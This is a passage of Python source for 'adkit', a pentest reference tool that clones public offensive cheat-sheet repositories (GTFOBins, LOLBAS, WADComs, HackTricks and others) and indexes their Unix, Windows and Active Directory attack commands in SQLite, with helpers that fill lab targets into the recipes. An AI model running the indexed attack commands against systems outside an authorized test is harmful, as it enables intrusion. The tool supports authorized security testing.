#!/usr/bin/env python3
"""adkit - one offline reference for Unix privesc, Windows LOLBAS and Active Directory tradecraft.

Aggregates upstream projects into one local SQLite index:

  * GTFOBins  (github.com/GTFOBins/GTFOBins.github.io)  - Unix binary abuse
  * LOLBAS    (github.com/LOLBAS-Project/LOLBAS)        - Windows living-off-the-land binaries
  * WADComs   (github.com/WADComs/WADComs.github.io)    - AD / Windows attack commands
  * HackTricks, PayloadsAllTheThings, InternalAllTheThings,
    The Hacker Recipes                                 - methodology and cheat sheets

Everything runs locally after `build`. Use it on hosts and networks you are
authorized to test.
"""
from __future__ import annotations

import argparse
import functools
import hashlib
import heapq
import hmac
import html
import ipaddress
import json
import os
import platform
import re
import shlex
import shutil
import socket
import sqlite3
import ssl
import stat
import subprocess
import sys
import tempfile
import time
import urllib.error
import urllib.request
from dataclasses import dataclass, field
from datetime import datetime, timezone
from pathlib import Path
from types import SimpleNamespace
from urllib.parse import parse_qsl, urlparse

__version__ = "0.6.0"

try:
    import yaml
except ImportError:  # pragma: no cover
    sys.exit("adkit needs PyYAML:  python3 -m pip install --user pyyaml")

BASE = Path(__file__).resolve().parent


def data_home() -> Path:
    """Where the index, sources and runbook live.

    A source checkout keeps everything next to the code. A pip-installed copy
    goes to the XDG data dir instead of writing into site-packages.
    `ADKIT_HOME` overrides both.
    """
    override = os.environ.get("ADKIT_HOME")
    if override:
        return Path(override).expanduser()
    if (BASE / "pyproject.toml").exists() or (BASE / "sources").exists():
        return BASE
    xdg = os.environ.get("XDG_DATA_HOME") or os.path.join(Path.home(), ".local", "share")
    return Path(xdg) / "adkit"


HOME = data_home()
SRC = HOME / "sources"
DB = HOME / "data" / "adkit.db"
RUNBOOK = HOME / "data" / "runbook.md"
SESSION_DIR = HOME / "data" / "sessions"
TAGS_FILE = HOME / "data" / "tags.json"
INTAKE_DIR = HOME / "data" / "intake"
INTAKE_MANIFEST = HOME / "data" / "intake.jsonl"
PLUGIN_DIR = HOME / "plugins"
CACHE_DIR = HOME / "data" / "cache"
SOURCE_CACHE_VERSION = 1

REPOS = {
    "gtfobins": "https://github.com/GTFOBins/GTFOBins.github.io.git",
    "lolbas": "https://github.com/LOLBAS-Project/LOLBAS.git",
    "wadcoms": "https://github.com/WADComs/WADComs.github.io.git",
    "hacktricks": "https://github.com/hacktricks-wiki/hacktricks.git",
    "payloads": "https://github.com/swisskyrepo/PayloadsAllTheThings.git",
    "internal": "https://github.com/swisskyrepo/InternalAllTheThings.git",
    "hackerrecipes": "https://github.com/The-Hacker-Recipes/The-Hacker-Recipes.git",
}

# repos where only a content subdirectory is wanted (keeps the images out)
SPARSE = {"hacktricks": ("src",), "hackerrecipes": ("docs/src",)}

# helper tooling cloned next to the index sources but never indexed
TOOL_REPOS = {
    "pkinit": "https://github.com/dirkjanm/PKINITtools.git",
}

# Markdown sources: repo, content dir, URL slug
MD_SOURCES = {
    "hacktricks": ("hacktricks-wiki/hacktricks", "src"),
    "payloads": ("swisskyrepo/PayloadsAllTheThings", "."),
    "internal": ("swisskyrepo/InternalAllTheThings", "docs"),
    "hackerrecipes": ("The-Hacker-Recipes/The-Hacker-Recipes", "docs/src"),
}

SCHEMA_VERSION = 1

SCHEMA = """
CREATE TABLE entries (
    id INTEGER PRIMARY KEY,
    source TEXT NOT NULL,
    name TEXT NOT NULL,
    platform TEXT DEFAULT '',
    description TEXT DEFAULT '',
    meta TEXT DEFAULT '{}'
);
CREATE TABLE techniques (
    id INTEGER PRIMARY KEY,
    entry_id INTEGER NOT NULL REFERENCES entries(id),
    kind TEXT DEFAULT '',
    command TEXT DEFAULT '',
    notes TEXT DEFAULT '',
    contexts TEXT DEFAULT '',
    mitre TEXT DEFAULT '',
    variants TEXT DEFAULT '{}'
);
CREATE VIRTUAL TABLE fts USING fts5(source, name, body);
CREATE TABLE facets (
    fkind TEXT NOT NULL,
    key TEXT NOT NULL,
    label TEXT DEFAULT '',
    description TEXT DEFAULT ''
);
CREATE TABLE meta (key TEXT PRIMARY KEY, value TEXT);
CREATE INDEX idx_entries_name ON entries(name COLLATE NOCASE);
CREATE INDEX idx_tech_entry ON techniques(entry_id);
"""


@dataclass
class Technique:
    kind: str = ""
    command: str = ""
    notes: str = ""
    contexts: str = ""
    mitre: str = ""
    variants: dict = field(default_factory=dict)


@dataclass
class Entry:
    source: str
    name: str
    platform: str = ""
    description: str = ""
    meta: dict = field(default_factory=dict)
    techs: list = field(default_factory=list)


# --------------------------------------------------------------------------- utils


def as_list(value):
    if value is None:
        return []
    if isinstance(value, (list, tuple)):
        return [str(v).strip() for v in value if str(v).strip()]
    return [str(value).strip()]


def split_frontmatter(text: str):
    """Split a `---...---`/`---...\u2026` YAML frontmatter block from its body."""
    lines = text.splitlines()
    if not lines or lines[0].strip() != "---":
        return {}, text
    for i in range(1, len(lines)):
        if lines[i].strip() in ("---", "..."):
            try:
                data = yaml.safe_load("\n".join(lines[1:i])) or {}
            except yaml.YAMLError:
                return {}, text
            return (data if isinstance(data, dict) else {}), "\n".join(lines[i + 1:])
    return {}, text


def clip(text: str, width: int = 120) -> str:
    flat = " ".join((text or "").split())
    return flat if len(flat) <= width else flat[: width - 1] + "\u2026"


def git_rev(path: Path) -> str:
    try:
        out = subprocess.run(
            ["git", "-C", str(path), "rev-parse", "--short", "HEAD"],
            capture_output=True, text=True, timeout=10,
        )
        return out.stdout.strip() or "unknown"
    except (OSError, subprocess.SubprocessError):
        return "unknown"


def git_branch(path: Path) -> str:
    try:
        out = subprocess.run(
            ["git", "-C", str(path), "rev-parse", "--abbrev-ref", "HEAD"],
            capture_output=True, text=True, timeout=10,
        )
        return out.stdout.strip() or "master"
    except (OSError, subprocess.SubprocessError):
        return "master"


# --------------------------------------------------------------------------- sources


def load_gtfobins(root: Path):
    functions_file = root / "_data" / "functions.yml"
    mitre = {}
    if functions_file.exists():
        for fn, spec in (yaml.safe_load(functions_file.read_text()) or {}).items():
            if isinstance(spec, dict):
                mitre[fn] = ", ".join(as_list(spec.get("mitre")))

    entries = []
    for path in sorted((root / "_gtfobins").iterdir()):
        if not path.is_file():
            continue
        data, _ = split_frontmatter(path.read_text(errors="replace"))
        techs = []
        for fn, items in (data.get("functions") or {}).items():
            for item in items or []:
                if not isinstance(item, dict):
                    continue
                contexts = item.get("contexts") or {}
                variants = {
                    ctx: spec["code"]
                    for ctx, spec in contexts.items()
                    if isinstance(spec, dict) and spec.get("code")
                }
                notes = []
                if item.get("comment"):
                    notes.append(str(item["comment"]).strip())
                if item.get("version"):
                    notes.append("version: " + str(item["version"]).strip())
                if item.get("from"):
                    notes.append("via: " + str(item["from"]).strip())
                caps = contexts.get("capabilities")
                if isinstance(caps, dict) and caps.get("list"):
                    notes.append("capabilities: " + ", ".join(as_list(caps.get("list"))))
                techs.append(Technique(
                    kind=fn,
                    command=str(item.get("code") or "").strip(),
                    notes=" ".join(notes),
                    contexts=", ".join(contexts.keys()),
                    mitre=mitre.get(fn, ""),
                    variants={k: str(v).strip() for k, v in variants.items()},
                ))
        entries.append(Entry(
            source="gtfobins",
            name=path.stem,
            platform="linux",
            description=str(data.get("comment") or "").strip(),
            meta={
                "url": f"https://gtfobins.github.io/gtfobins/{path.stem}/",
                "aliases": as_list(data.get("alias")),
            },
            techs=techs,
        ))
    return entries


def load_lolbas(root: Path):
    entries = []
    for path in sorted((root / "yml").rglob("*.yml")):
        try:
            data = yaml.safe_load(path.read_text(errors="replace"))
        except yaml.YAMLError as exc:
            print(f"  ! skipped {path.name}: {exc}", file=sys.stderr)
            continue
        if not isinstance(data, dict):
            continue
        name = str(data.get("Name") or path.stem)
        techs, paths, oses, mitre_ids = [], [], [], []
        for cmd in data.get("Commands") or []:
            if not isinstance(cmd, dict):
                continue
            oses.extend(as_list(cmd.get("OperatingSystem")))
            mitre_ids.extend(as_list(cmd.get("MitreID")))
            techs.append(Technique(
                kind=str(cmd.get("Category") or ""),
                command=str(cmd.get("Command") or "").strip(),
                notes=" ".join(filter(None, [
                    str(cmd.get("Description") or "").strip(),
                    f"usecase: {cmd['Usecase']}" if cmd.get("Usecase") else "",
                    f"privileges: {cmd['Privileges']}" if cmd.get("Privileges") else "",
                    f"os: {cmd['OperatingSystem']}" if cmd.get("OperatingSystem") else "",
                ])),
                contexts=str(cmd.get("Privileges") or ""),
                mitre=str(cmd.get("MitreID") or ""),
            ))
        for item in data.get("Full_Path") or []:
            if isinstance(item, dict) and item.get("Path"):
                paths.append(str(item["Path"]))
        parent = path.parent.name
        slug = path.stem
        url = (f"https://lolbas-project.github.io/lolbas/{parent}/{slug}/"
               if parent == "Binaries" else "https://lolbas-project.github.io/")
        entries.append(Entry(
            source="lolbas",
            name=name,
            platform="windows",
            description=str(data.get("Description") or "").strip(),
            meta={
                "url": url,
                "paths": paths,
                "os": sorted(set(oses)),
                "mitre": sorted(set(mitre_ids)),
                "repo_path": str(path.relative_to(root)),
            },
            techs=techs,
        ))
    return entries


# markdown docs: index one entry per page, one technique per fenced code block
SKIP_LANGS = {"mermaid", "markdown", "md", "diff", "csv", "json", "html", "css",
              "dockerfile"}
MAX_BLOCK = 3000
MAX_TECHS = 60
HEADING_RE = re.compile(r"^(#{1,6})\s+(.+?)\s*$")
# mkdocs-material tab labels ("=== UNIX-like") group the commands that follow
TAB_RE = re.compile(r"^===\s+(.+?)\s*$")


def load_markdown(root: Path, source: str) -> list:
    repo, content_root = MD_SOURCES[source]
    base = root / content_root
    branch = git_branch(root)
    entries = []
    for path in sorted(base.rglob("*.md")):
        rel = path.relative_to(base)
        if any(part.startswith(".") for part in rel.parts):
            continue
        front, body = split_frontmatter(path.read_text(errors="replace"))
        desc = str(front.get("description") or "").strip()
        if desc.upper().startswith(("MITRE", "HTTP")) or len(desc) < 12:
            desc = ""
        lines = body.splitlines()
        title, description, current = "", desc, "notes"
        techs, i = [], 0
        while i < len(lines):
            line = lines[i]
            if line.startswith("```"):
                lang = line[3:].strip().lower()
                buf, i = [], i + 1
                while i < len(lines) and not lines[i].startswith("```"):
                    buf.append(lines[i])
                    i += 1
                i += 1
                code = "\n".join(buf).strip("\n")
                if (code and lang not in SKIP_LANGS and len(code) <= MAX_BLOCK
                        and len(techs) < MAX_TECHS):
                    techs.append(Technique(kind=current, command=code))
                continue
            heading = HEADING_RE.match(line)
            if heading:
                if len(heading.group(1)) == 1 and not title:
                    title = heading.group(2)
                current = heading.group(2)
            elif TAB_RE.match(line):
                current = TAB_RE.match(line).group(1)
            elif not description and line.strip():
                clean = line.strip()
                if not clean.startswith(("{{", ">", "|", "---", "<", "*", "!", "[")):
                    description = clean
            i += 1

        if not techs:
            continue
        name = (title or path.stem)[:90]
        where = str(rel).lower()
        platform = "windows" if ("windows" in where or "active-directory" in where) \
            else "linux" if "linux" in where else ""
        parts = [content_root] if content_root != "." else []
        parts.append(str(rel))
        entries.append(Entry(
            source=source,
            name=name,
            platform=platform,
            description=description[:600],
            meta={
                "url": f"https://github.com/{repo}/blob/{branch}/" + "/".join(parts),
                "path": str(rel),
            },
            techs=techs,
        ))
    return entries


def load_hacktricks(root: Path):
    return load_markdown(root, "hacktricks")


def load_payloads(root: Path):
    return load_markdown(root, "payloads")


def load_internal(root: Path):
    return load_markdown(root, "internal")


def load_hackerrecipes(root: Path):
    return load_markdown(root, "hackerrecipes")


def load_wadcoms(root: Path):
    facets = []
    for fkind, filename in (
        ("items", "items.yml"),
        ("services", "services.yml"),
        ("attacks", "attack_types.yml"),
    ):
        path = root / "_data" / filename
        if not path.exists():
            continue
        for key, spec in (yaml.safe_load(path.read_text(errors="replace")) or {}).items():
            if isinstance(spec, dict):
                facets.append((fkind, key, spec.get("label") or key,
                               str(spec.get("description") or "").strip()))

    entries = []
    for path in sorted((root / "_wadcoms").glob("*.md")):
        data, _ = split_frontmatter(path.read_text(errors="replace"))
        items = as_list(data.get("items"))
        services = as_list(data.get("services"))
        attacks = as_list(data.get("attack_types"))
        oses = as_list(data.get("OS"))
        refs = as_list(data.get("references"))
        entries.append(Entry(
            source="wadcoms",
            name=path.stem,
            platform=",".join(oses),
            description=str(data.get("description") or "").strip(),
            meta={
                "url": f"https://wadcoms.github.io/wadcoms/{path.stem}/",
                "items": items,
                "services": services,
                "attacks": attacks,
                "os": oses,
                "references": refs,
            },
            techs=[Technique(
                kind=", ".join(attacks) or "reference",
                command=str(data.get("command") or "").strip(),
            )],
        ))
    return entries, facets


# --------------------------------------------------------------------------- build


def ensure_sources(refresh: bool):
    SRC.mkdir(parents=True, exist_ok=True)
    for key, url in REPOS.items():
        dest = SRC / key
        if (dest / ".git").exists():
            if refresh:
                print(f"  updating {key}")
                subprocess.run(["git", "-C", str(dest), "pull", "--ff-only", "-q"],
                               check=False, timeout=300)
        else:
            print(f"  cloning {key}")
            cmd = ["git", "clone", "--depth", "1", "-q"]
            if key in SPARSE:
                cmd += ["--filter=blob:none", "--sparse"]
            cmd += [url, str(dest)]
            subprocess.run(cmd, check=True, timeout=600)
            if key in SPARSE:
                subprocess.run(["git", "-C", str(dest), "sparse-checkout", "set",
                                *SPARSE[key]], check=False, timeout=180)

    for key, url in TOOL_REPOS.items():
        dest = SRC / key
        if not (dest / ".git").exists():
            print(f"  cloning {key}")
            subprocess.run(["git", "clone", "--depth", "1", "-q", url, str(dest)],
                           check=False, timeout=300)


def _dump_cache(value):
    if isinstance(value, tuple):
        return {"tuple": [_dump_cache(item) for item in value]}
    if isinstance(value, list):
        return [_dump_cache(item) for item in value]
    if isinstance(value, Entry):
        return {"entry": {"source": value.source, "name": value.name,
                          "platform": value.platform,
                          "description": value.description,
                          "meta": value.meta,
                          "techs": [_dump_cache(t) for t in value.techs]}}
    if isinstance(value, Technique):
        return {"technique": {"kind": value.kind, "command": value.command,
                              "notes": value.notes, "contexts": value.contexts,
                              "mitre": value.mitre, "variants": value.variants}}
    return value


def _load_cache(value):
    if isinstance(value, dict) and "tuple" in value:
        return tuple(_load_cache(item) for item in value["tuple"])
    if isinstance(value, list):
        return [_load_cache(item) for item in value]
    if isinstance(value, dict) and "entry" in value:
        data = value["entry"]
        return Entry(source=data["source"], name=data["name"],
                     platform=data.get("platform", ""),
                     description=data.get("description", ""),
                     meta=data.get("meta") or {},
                     techs=[_load_cache(t) for t in data.get("techs") or []])
    if isinstance(value, dict) and "technique" in value:
        data = value["technique"]
        return Technique(kind=data.get("kind", ""), command=data.get("command", ""),
                         notes=data.get("notes", ""), contexts=data.get("contexts", ""),
                         mitre=data.get("mitre", ""), variants=data.get("variants") or {})
    return value


def git_revision(root: Path) -> str:
    """Return the full immutable commit revision for a Git-backed source."""
    try:
        result = subprocess.run(
            ["git", "-C", str(root), "rev-parse", "HEAD"],
            capture_output=True, text=True, timeout=10, check=True,
        )
        return result.stdout.strip()
    except (OSError, subprocess.SubprocessError):
        return "unknown"


def git_tree_digest(root: Path) -> str:
    """Return the content-addressed Git tree digest for a source snapshot."""
    try:
        result = subprocess.run(
            ["git", "-C", str(root), "rev-parse", "HEAD^{tree}"],
            capture_output=True, text=True, timeout=10, check=True,
        )
        return result.stdout.strip()
    except (OSError, subprocess.SubprocessError):
        return ""


def source_fingerprint(root: Path) -> str:
    if (root / ".git").exists():
        return git_tree_digest(root) or git_revision(root)
    # Non-Git fixtures and imported source bundles use a content digest.
    digest = hashlib.sha256()
    for path in sorted(p for p in root.rglob("*") if p.is_file()):
        if ".git" in path.parts:
            continue
        try:
            relative = path.relative_to(root).as_posix().encode("utf-8")
            digest.update(len(relative).to_bytes(8, "big"))
            digest.update(relative)
            with path.open("rb") as source_file:
                for chunk in iter(lambda: source_file.read(1024 * 1024), b""):
                    digest.update(chunk)
        except OSError:
            continue
    return digest.hexdigest()


def source_provenance(name: str, retrieved_at: str) -> dict:
    """Describe the exact source snapshot used to construct the offline index."""
    root = SRC / name
    license_files = []
    if root.exists():
        for path in sorted(
            p for p in root.rglob("*")
            if p.is_file() and p.name.upper().startswith(("LICENSE", "COPYING", "NOTICE"))
        ):
            try:
                license_files.append({
                    "path": path.relative_to(root).as_posix(),
                    "sha256": hashlib.sha256(path.read_bytes()).hexdigest(),
                })
            except OSError:
                continue
    revision = git_revision(root) if root.exists() else "unknown"
    content_digest = git_tree_digest(root) if root.exists() else ""
    if not content_digest and root.exists():
        content_digest = source_fingerprint(root)
    return {
        "name": name,
        "source_url": REPOS[name],
        "revision": revision,
        "retrieved_at": retrieved_at,
        "content_digest": content_digest or "unavailable",
        "license_metadata": {
            "status": "recorded" if license_files else "not-found",
            "files": license_files,
        },
    }


def load_cached(name: str, loader, full: bool = False):
    """Parse a source once per revision/tree fingerprint, then reuse the cache."""
    root = SRC / name
    if not root.exists():
        raise SystemExit(f"missing source {root} \u2014 run: python3 {Path(__file__).name} build")
    fingerprint = source_fingerprint(root)
    cache = CACHE_DIR / f"{name}.json"
    if not full and cache.exists():
        try:
            data = json.loads(cache.read_text())
            if data.get("version") == SOURCE_CACHE_VERSION \
                    and data.get("fingerprint") == fingerprint:
                return _load_cache(data["payload"])
        except (OSError, ValueError, KeyError):
            pass
    value = loader(root)
    try:
        CACHE_DIR.mkdir(parents=True, exist_ok=True)
        _write_private(cache, json.dumps({"version": SOURCE_CACHE_VERSION,
                                          "fingerprint": fingerprint,
                                          "payload": _dump_cache(value)}))
        os.chmod(cache, 0o644)
    except OSError:
        pass
    return value


def load_plugins(root: Path | None = None) -> list:
    """Declarative local sources: YAML/JSON files in ``plugins/``.

    No Python is imported. Each file names a source and a list of entries:

        source: my-lab
        entries:
          - name: CustomTool
            platform: windows
            description: ...
            commands:
              - kind: shell
                command: CustomTool.exe --flag
    """
    root = root or PLUGIN_DIR
    if not root.exists():
        return []
    entries = []
    paths = sorted([*root.glob("*.yml"), *root.glob("*.yaml"),
                    *root.glob("*.json")])
    for path in paths:
        try:
            if path.suffix == ".json":
                data = json.loads(path.read_text())
            else:
                data = yaml.safe_load(path.read_text())
        except (OSError, ValueError, yaml.YAMLError) as exc:
            print(f"  ! skipped plugin {path.name}: {exc}", file=sys.stderr)
            continue
        if not isinstance(data, dict):
            print(f"  ! skipped plugin {path.name}: expected an object",
                  file=sys.stderr)
            continue
        source = str(data.get("source") or path.stem)
        for spec in data.get("entries") or []:
            if not isinstance(spec, dict) or not spec.get("name"):
                continue
            techs = []
            for item in spec.get("commands") or []:
                if isinstance(item, str):
                    techs.append(Technique(command=item))
                elif isinstance(item, dict) and item.get("command"):
                    techs.append(Technique(
                        kind=str(item.get("kind") or ""),
                        command=str(item["command"]),
                        notes=str(item.get("notes") or ""),
                        contexts=str(item.get("contexts") or ""),
                        mitre=str(item.get("mitre") or "")))
            meta = spec.get("meta") if isinstance(spec.get("meta"), dict) else {}
            if spec.get("aliases"):
                meta = {**meta, "aliases": as_list(spec.get("aliases"))}
            entries.append(Entry(
                source=source, name=str(spec["name"]),
                platform=str(spec.get("platform") or ""),
                description=str(spec.get("description") or ""),
                meta=meta, techs=techs))
    return entries


def load_shim(name: str, loader):
    root = SRC / name
    if not root.exists():
        raise SystemExit(f"missing source {root} — run: python3 {Path(__file__).name} build")
    return loader(root)


def build_index(refresh: bool = False, full: bool = False) -> None:
    ensure_sources(refresh)
    DB.parent.mkdir(parents=True, exist_ok=True)
    staging = DB.parent / (DB.name + ".tmp")
    if staging.exists():
        staging.unlink()
    conn = sqlite3.connect(staging)
    try:
        conn.executescript(SCHEMA)

        print("  parsing sources" + (" (full)" if full else ""))
        gtfobins = load_cached("gtfobins", load_gtfobins, full)
        lolbas = load_cached("lolbas", load_lolbas, full)
        wadcoms, facets = load_cached("wadcoms", load_wadcoms, full)
        hacktricks = load_cached("hacktricks", load_hacktricks, full)
        payloads = load_cached("payloads", load_payloads, full)
        internal = load_cached("internal", load_internal, full)
        hackerrecipes = load_cached("hackerrecipes", load_hackerrecipes, full)
        plugins = load_plugins()

        counts = {}
        for entry in (gtfobins + lolbas + wadcoms + hacktricks + payloads + internal
                      + hackerrecipes + plugins):
            cur = conn.execute(
                "INSERT INTO entries(source, name, platform, description, meta) VALUES (?,?,?,?,?)",
                (entry.source, entry.name, entry.platform, entry.description,
                 json.dumps(entry.meta)),
            )
            eid = cur.lastrowid
            counts[entry.source] = counts.get(entry.source, 0) + 1
            for tech in entry.techs:
                conn.execute(
                    "INSERT INTO techniques(entry_id, kind, command, notes, contexts, mitre, variants)"
                    " VALUES (?,?,?,?,?,?,?)",
                    (eid, tech.kind, tech.command, tech.notes, tech.contexts, tech.mitre,
                     json.dumps(tech.variants)),
                )
            body = "\n".join([entry.description] + [t.command + " " + t.notes + " " + t.kind
                                                    for t in entry.techs])
            conn.execute("INSERT INTO fts(rowid, source, name, body) VALUES (?,?,?,?)",
                         (eid, entry.source, entry.name, body[:20000]))

        conn.executemany("INSERT INTO facets(fkind, key, label, description) VALUES (?,?,?,?)",
                         facets)
        built_at = datetime.now(timezone.utc)
        retrieved_at = built_at.isoformat()
        conn.executemany("INSERT INTO meta(key, value) VALUES (?,?)", [
            ("schema_version", str(SCHEMA_VERSION)),
            ("built_at", built_at.strftime("%Y-%m-%d %H:%M UTC")),
            ("commits", json.dumps({k: git_rev(SRC / k) for k in REPOS})),
            ("source_manifest", json.dumps(
                [source_provenance(name, retrieved_at) for name in REPOS],
                sort_keys=True,
            )),
        ])
        conn.commit()
        integrity = conn.execute("PRAGMA integrity_check").fetchone()
        if not integrity or integrity[0] != "ok":
            raise RuntimeError("staged index failed SQLite integrity_check")
        total_techs = conn.execute("SELECT COUNT(*) FROM techniques").fetchone()[0]
    except BaseException:
        conn.close()
        staging.unlink(missing_ok=True)
        raise
    conn.close()
    os.replace(staging, DB)
    print(f"  indexed {sum(counts.values())} entries / {total_techs} techniques -> {DB}")
    print("  " + "  ".join(f"{k}={v}" for k, v in sorted(counts.items())))


# --------------------------------------------------------------------------- queries


# Connections are tracked so a command can close everything it opened, even when
# it exits through SystemExit or an exception. Without this, closing relied on
# the interpreter shutting down, which Python reports as ResourceWarning.
_OPEN_CONNECTIONS: list = []


def connect():
    if not DB.exists():
        raise SystemExit(f"no index at {DB} — run: python3 {Path(__file__).name} build")
    conn = sqlite3.connect(DB)
    conn.row_factory = sqlite3.Row
    conn.execute("PRAGMA busy_timeout = 5000")
    try:
        row = conn.execute(
            "SELECT value FROM meta WHERE key = 'schema_version'").fetchone()
    except sqlite3.OperationalError:
        row = None
    if row and int(row[0]) > SCHEMA_VERSION:
        conn.close()
        raise SystemExit(f"index schema {row[0]} is newer than adkit {SCHEMA_VERSION} "
                         f"— upgrade adkit or run: {Path(__file__).name} build")
    _OPEN_CONNECTIONS.append(conn)
    return conn


def release(conn) -> None:
    """Close a tracked connection and forget it."""
    try:
        if conn is not None:
            conn.close()
    finally:
        while conn in _OPEN_CONNECTIONS:
            _OPEN_CONNECTIONS.remove(conn)


def closes_connections(func):
    """Close every connection opened during this call, including on SystemExit.

    Reentrant: a nested decorated call only closes what it opened, so an outer
    command's connection is not closed underneath it.
    """
    @functools.wraps(func)
    def wrapper(*args, **kwargs):
        mark = len(_OPEN_CONNECTIONS)
        try:
            return func(*args, **kwargs)
        finally:
            while len(_OPEN_CONNECTIONS) > mark:
                _OPEN_CONNECTIONS.pop().close()
    return wrapper


TOKEN = re.compile(r"[A-Za-z0-9_]+")


def fts_query(text: str):
    tokens = TOKEN.findall(text or "")
    if not tokens:
        return None
    return " AND ".join(f'"{tok}"*' for tok in tokens)


def fetch(conn, query=None):
    rows = []
    if query:
        fq = fts_query(query)
        if fq:
            try:
                rows = conn.execute(
                    "SELECT e.* FROM fts JOIN entries e ON e.id = fts.rowid"
                    " WHERE fts MATCH ? ORDER BY rank",
                    (fq,),
                ).fetchall()
            except sqlite3.OperationalError:
                rows = []
        if not rows:
            like = f"%{query}%"
            rows = conn.execute(
                "SELECT DISTINCT e.* FROM entries e LEFT JOIN techniques t ON t.entry_id = e.id"
                " WHERE e.name LIKE ? OR e.description LIKE ? OR t.command LIKE ?"
                " ORDER BY e.source, e.name",
                (like, like, like),
            ).fetchall()
    else:
        rows = conn.execute("SELECT * FROM entries ORDER BY source, name").fetchall()
    return rows


def lookup_source_provenance(conn, source):
    """Return the build-time provenance record for one indexed source."""
    row = conn.execute(
        "SELECT value FROM meta WHERE key = 'source_manifest'"
    ).fetchone()
    if not row:
        return None
    try:
        manifest = json.loads(row["value"])
    except (TypeError, ValueError):
        return None
    if not isinstance(manifest, list):
        return None
    return next(
        (item for item in manifest
         if isinstance(item, dict) and item.get("name") == source),
        None,
    )


def techs_for(conn, eid):
    return conn.execute(
        "SELECT * FROM techniques WHERE entry_id = ? ORDER BY id", (eid,)
    ).fetchall()


# --------------------------------------------------------------------------- interactive


def clipboard_command():
    for cmd in (
        ["wl-copy"],
        ["xclip", "-selection", "clipboard"],
        ["xsel", "--clipboard", "--input"],
        ["pbcopy"],
        ["clip.exe"],
    ):
        if shutil.which(cmd[0]):
            return cmd
    return None


IMPPACKET_DIRS = (
    "/usr/share/doc/python3-impacket/examples",
    "/usr/local/share/impacket",
    "/opt/impacket/examples",
    # local tool checkouts (PKINITtools etc.)
    SRC / "pkinit",
    HOME / "tools",
)


PY_EXES = ("python", "python3")


def _resolve_segment(seg: str) -> str:
    """Rewrite one shell segment, keeping any `VAR=value` prefixes in front."""
    parts = seg.split()
    i = 0
    while i < len(parts) and re.fullmatch(r"[A-Za-z_][A-Za-z0-9_]*=.*", parts[i]):
        i += 1
    if i >= len(parts) or Path(parts[i]).name not in PY_EXES or len(parts) < i + 2:
        return seg
    script = Path(parts[i + 1]).name
    if not script.endswith(".py") or shutil.which(script):
        return seg
    rest = parts[i + 2:]
    wrapper = shutil.which("impacket-" + script[:-3])
    if wrapper:
        return " ".join([*parts[:i], wrapper, *rest])
    for base in IMPPACKET_DIRS:
        candidate = Path(base) / script
        if candidate.is_file():
            return " ".join([*parts[:i], parts[i], str(candidate), *rest])
    return seg


def resolve_command(cmd: str) -> str:
    """Point `python3 foo.py` at the impacket entry point this host actually has.

    WADComs recipes assume the impacket scripts are on PATH. Kali ships
    `impacket-foo` wrappers and keeps the raw scripts under /usr/share/doc, so
    the literal command fails even though the tool is installed. Handles
    `VAR=value` prefixes and `;`-chained lines (`KRB5CCNAME=x; python3 psexec.py`).
    """
    if "\n" in cmd:
        return cmd
    if ";" not in cmd:
        return _resolve_segment(cmd)
    return "; ".join(_resolve_segment(seg.strip()) for seg in cmd.split(";"))


def split_targets(value: str | None) -> list[str]:
    """Turn `a,b c` (or a repeated flag) into separate endpoints."""
    if not value:
        return []
    items = value if isinstance(value, (list, tuple)) else re.split(r"[,\s]+", str(value))
    return [str(item).strip() for item in items if str(item).strip()]


TEST_DOMAIN_RE = re.compile(r"\btest\.local\b", re.IGNORECASE)
TEST_DC_RE = re.compile(r"\b10\.10\.10\.1\b")


def apply_target(cmd: str, domain: str | None = None, dc: str | None = None,
                 host: str | None = None, fixture: str | None = None) -> str:
    """Swap the WADComs fixtures (test.local, 10.10.10.1) for the lab's values.

    Also fills the DOMAIN/DC/HOST placeholders in the fallback templates.
    `fixture` overrides what the 10.10.10.1 recipe target becomes: remote
    execution lands on `--host`, while `-dc-ip DC` keeps the domain controller.
    """
    if not domain and not dc and not host and not fixture:
        return cmd
    out = cmd
    if domain:
        out = TEST_DOMAIN_RE.sub(domain, out)
        out = out.replace("$DOMAIN", domain)
        out = re.sub(r"\bDOMAIN\b", domain, out)
    if dc:
        out = TEST_DC_RE.sub(fixture or dc, out)
        out = re.sub(r"\bDC\b", dc, out)
    elif fixture:
        out = TEST_DC_RE.sub(fixture, out)
    if host:
        out = re.sub(r"\bHOST\b", host, out)
    return out


def executable_of(cmd: str) -> str:
    """First real executable in a recipe line, skipping comments and env prefixes."""
    parts = cmd.split()
    i = 0
    while i < len(parts) and not parts[i].startswith("#") and "=" in parts[i] \
            and not parts[i].startswith("-"):
        i += 1
    if i >= len(parts) or parts[i].startswith("#"):
        return ""
    return parts[i]


def yank(text: str) -> bool:
    cmd = clipboard_command()
    if not cmd:
        return False
    try:
        subprocess.run(cmd, input=text.encode(), check=True, timeout=10,
                       stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        return True
    except (OSError, subprocess.SubprocessError):
        return False


BINARY_MAGIC = {
    b"\x7fELF": "linux",
    b"MZ": "win32",
    b"\xcf\xfa\xed\xfe": "darwin",
    b"\xce\xfa\xed\xfe": "darwin",
    b"\xca\xfe\xba\xbe": "darwin",
}


def host_family() -> str:
    """The binary family this interpreter runs."""
    if sys.platform.startswith("win"):
        return "win32"
    if sys.platform == "darwin":
        return "darwin"
    return "linux"


def binary_family(path: Path) -> str:
    """Best effort at the host family a file was built for, from its magic.

    An empty string means "not a native binary we recognise" (a script, for
    example), which is allowed to run anywhere.
    """
    try:
        with open(path, "rb") as handle:
            head = handle.read(4)
    except OSError:
        return ""
    if head.startswith(b"#!"):
        return ""
    for magic, family in BINARY_MAGIC.items():
        if head.startswith(magic):
            return family
    return ""


def binary_runs_here(path: Path) -> bool:
    family = binary_family(path)
    return not family or family == host_family()


def fzf_binary() -> str | None:
    """The bundled fzf when it fits this host, otherwise whatever is on PATH."""
    local = BASE / "bin" / "fzf"
    if local.is_file() and os.access(local, os.X_OK) and binary_runs_here(local):
        return str(local)
    return shutil.which("fzf")


def run_fzf(options, lines) -> str | None:
    """Run fzf over `lines`; return the selection, or None if the user aborted."""
    try:
        proc = subprocess.run(
            [fzf_binary() or "fzf", *options], input="\n".join(lines), text=True,
            capture_output=True,
        )
    except FileNotFoundError:
        raise SystemExit("fzf not found \u2014 install it: sudo apt install fzf") from None
    if proc.returncode != 0:
        return None
    return proc.stdout.strip() or None


@closes_connections
def preview_entry(eid: int) -> None:
    conn = connect()
    row = conn.execute("SELECT * FROM entries WHERE id = ?", (eid,)).fetchone()
    if row:
